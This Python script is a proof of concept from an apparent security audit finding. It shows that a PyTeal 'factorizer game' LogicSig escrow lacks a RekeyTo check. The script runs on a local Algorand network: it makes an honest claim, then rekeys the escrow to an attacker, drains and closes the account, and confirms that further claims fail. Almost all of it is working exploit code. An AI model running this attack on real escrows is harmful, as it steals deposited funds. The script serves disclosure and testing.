#!/usr/bin/env python3
"""
F2 - examples/signature/factorizer_game.py: missing RekeyTo constraint.
Every other signature example asserts Txn.rekey_to() == Global.zero_address();
factorizer_game does not. An attacker who knows the public roots submits a valid
prize claim with RekeyTo = attacker. The LogicSig approves it, the escrow's
AuthAddr is reassigned to the attacker, and the attacker drains the ENTIRE
remaining balance with an ordinary signature (no LogicSig required). The contract
is permanently taken over.
Flow: setup -> normal claim -> exploit (rekey) -> full drain + account close ->
further LogicSig claims rejected. Environment: localnet. The example is imported
verbatim from PYTEAL_REPO; the escrow address is derived via algod.compile.
"""
import base64, importlib.util, inspect, json, os, time
from pathlib import Path
from algosdk import account, encoding, mnemonic, transaction, kmd
from algosdk.v2client import algod
from algosdk.error import AlgodHTTPError
from pyteal import compileTeal, Mode
ALGOD_URL   = os.environ.get("ALGOD_URL", "http://localhost:4001")
ALGOD_TOKEN = os.environ.get("ALGOD_TOKEN", "a" * 64)
KMD_URL     = os.environ.get("KMD_URL", "http://localhost:4002")
KMD_TOKEN   = os.environ.get("KMD_TOKEN", "a" * 64)
PYTEAL_REPO = Path(os.environ.get("PYTEAL_REPO", ".")).resolve()
TEAL_VERSION = 6
A, P, Q = 1, 5, 7
B, C = A * (P + Q), A * P * Q                          # b=12, c=35
PRIZE = int(os.environ.get("FACT_PRIZE", 10_000_000)) # perfect-fit prize: 10 ALGO
ROOTS = [P.to_bytes(8, "big"), Q.to_bytes(8, "big")]
ART = Path(__file__).parent
client = algod.AlgodClient(ALGOD_TOKEN, ALGOD_URL)
spec = importlib.util.spec_from_file_location(
    "factorizer_game", PYTEAL_REPO / "examples/signature/factorizer_game.py")
mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod)
def build_logicsig():
    """The example exposes logicsig(a, p, q) on a factorizer object (module-level
    instance or class). Resolve that callable and build the expression with the
    public roots p, q."""
    obj = getattr(mod, "factorizer", None)
    if obj is not None and hasattr(obj, "logicsig"):
        return obj.logicsig(A, P, Q)
    if callable(getattr(mod, "logicsig", None)):
        return mod.logicsig(A, P, Q)
    for _, cls in inspect.getmembers(mod, inspect.isclass):
        if cls.__module__ != mod.__name__ or not hasattr(cls, "logicsig"):
            continue
        params = list(inspect.signature(cls.__init__).parameters)[1:]
        try:
            inst = cls(A, B, C) if len(params) >= 3 else cls(A, P, Q)
        except Exception:
            inst = cls()
        return inst.logicsig(A, P, Q)
    raise RuntimeError("cannot locate logicsig(a, p, q) in factorizer_game.py")
def compile_signature(expr):
    """Compile in Signature mode with constant assembly enabled. Supports both
    keyword conventions used across PyTeal releases."""
    kwargs = {"mode": Mode.Signature, "version": TEAL_VERSION}
    params = inspect.signature(compileTeal).parameters
    if "assemble_constants" in params:
        kwargs["assemble_constants"] = True
    elif "assembleConstants" in params:
        kwargs["assembleConstants"] = True
    return compileTeal(expr, **kwargs)
teal = compile_signature(build_logicsig())
# Static evidence: the compiled program never constrains the RekeyTo field.
assert "RekeyTo" not in teal, "program constrains RekeyTo; finding does not apply"
print("static check: compiled program contains NO RekeyTo constraint")
comp = client.compile(teal)
ESCROW = comp["hash"]
PROGRAM = base64.b64decode(comp["result"])
(ART / "factorizer.teal").write_text(teal)
def funder():
    mn = os.environ.get("FUNDED_MNEMONIC")
    if mn:
        sk = mnemonic.to_private_key(mn); return account.address_from_private_key(sk), sk
    k = kmd.KMDClient(KMD_TOKEN, KMD_URL)
    wid = next(w["id"] for w in k.list_wallets() if w["name"] == "unencrypted-default-wallet")
    wh = k.init_wallet_handle(wid, ""); addr = k.list_keys(wh)[0]
    return addr, k.export_key(wh, "", addr)
def sp():
    p = client.suggested_params(); p.fee = 1000; p.flat_fee = True; return p
def send(txn, sk):
    return transaction.wait_for_confirmation(client, client.send_transaction(txn.sign(sk)), 10)
def send_lsig(txn, lsig):
    stxn = transaction.LogicSigTransaction(txn, lsig)
    return transaction.wait_for_confirmation(client, client.send_raw_transaction(encoding.msgpack_encode(stxn)), 10)
def bal(addr):
    try: return client.account_info(addr)["amount"]
    except AlgodHTTPError: return 0
def auth(addr):
    try: return client.account_info(addr).get("auth-addr")
    except AlgodHTTPError: return None
def dump(name, obj): (ART / name).write_text(json.dumps(obj, indent=2, default=str))
FUNDER, FUNDER_SK = funder()
ATTACKER_SK, ATTACKER = account.generate_account()
SOLVER_SK, SOLVER     = account.generate_account()
send(transaction.PaymentTxn(FUNDER, sp(), ATTACKER, 5_000_000, note=b"poc"), FUNDER_SK)
send(transaction.PaymentTxn(FUNDER, sp(), SOLVER,   5_000_000, note=b"poc"), FUNDER_SK)
print("=" * 72); print("SETUP - fund the game escrow with 100 ALGO")
print("=" * 72)
topup = 100_000_000 - bal(ESCROW)
if topup > 0:
    send(transaction.PaymentTxn(FUNDER, sp(), ESCROW, topup, note=b"fund"), FUNDER_SK)
before = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW)}
dump("before.json", before)
print(f"BEFORE: escrow={ESCROW}")
print(f"        balance={before['escrow_balance']/1e6} ALGO  auth-addr={before['escrow_auth_addr']}")
assert before["escrow_balance"] == 100_000_000 and before["escrow_auth_addr"] is None
print("\n" + "=" * 72); print("NORMAL FLOW - an honest solver claims the prize")
print("=" * 72)
lsig = transaction.LogicSig(PROGRAM, args=ROOTS)
claim = transaction.PaymentTxn(ESCROW, sp(), SOLVER, PRIZE, note=b"claim")
send_lsig(claim, lsig)
print(f"honest claim paid {PRIZE/1e6} ALGO; escrow now {bal(ESCROW)/1e6} ALGO")
assert bal(SOLVER) >= 5_000_000 + PRIZE - 1000
print("PASS: game works as designed for a legitimate claim.\n")
print("=" * 72); print("EXPLOIT - valid claim + RekeyTo=attacker (1 transaction)")
print("=" * 72)
bal_before_exploit = bal(ESCROW)
evil = transaction.PaymentTxn(ESCROW, sp(), ATTACKER, PRIZE, note=b"claim", rekey_to=ATTACKER)
send_lsig(evil, transaction.LogicSig(PROGRAM, args=ROOTS))
after_rekey = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW)}
dump("after_rekey.json", after_rekey)
print(f"AFTER-1: escrow auth-addr = {after_rekey['escrow_auth_addr']}")
assert after_rekey["escrow_auth_addr"] == ATTACKER
print("PASS: escrow signing authority transferred to the attacker.\n")
print("=" * 72); print("FINAL IMPACT - drain everything with an ORDINARY signature")
print("=" * 72)
drain = transaction.PaymentTxn(ESCROW, sp(), ATTACKER, 0, note=b"drain", close_remainder_to=ATTACKER)
send(drain, ATTACKER_SK)
attacker_gain = bal(ATTACKER)
after = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW),
         "attacker_balance": attacker_gain}
dump("after.json", after)
print(f"AFTER-2: escrow balance = {after['escrow_balance']}  (account closed)")
print(f"         attacker holds {attacker_gain/1e6} ALGO")
assert after["escrow_balance"] == 0
assert attacker_gain >= bal_before_exploit - 2000
print("PASS: entire escrow drained; contract permanently taken over.\n")
print("=" * 72); print("NEGATIVE CONTROL - further LogicSig claims are rejected")
print("=" * 72)
stxn = transaction.LogicSigTransaction(
    transaction.PaymentTxn(ESCROW, sp(), ATTACKER, PRIZE, note=b"again"),
    transaction.LogicSig(PROGRAM, args=ROOTS))
try:
    txid = client.send_raw_transaction(encoding.msgpack_encode(stxn))
except Exception as e:
    print(f"further lsig claim rejected at submit: {str(e)[:160]}")
else:
    err, end = None, time.time() + 15
    while time.time() < end:
        try: info = client.pending_transaction_info(txid)
        except Exception: info = {}
        if info.get("pool-error"):
            err = info["pool-error"]; break
        if info.get("confirmed-round", 0) > 0:
            raise AssertionError("post-takeover claim unexpectedly confirmed")
        time.sleep(0.2)
    assert err, "no rejection observed before timeout"
    print(f"further lsig claim rejected: {err[:160]}")
print("\nALL F2 CHECKS PASSED.")
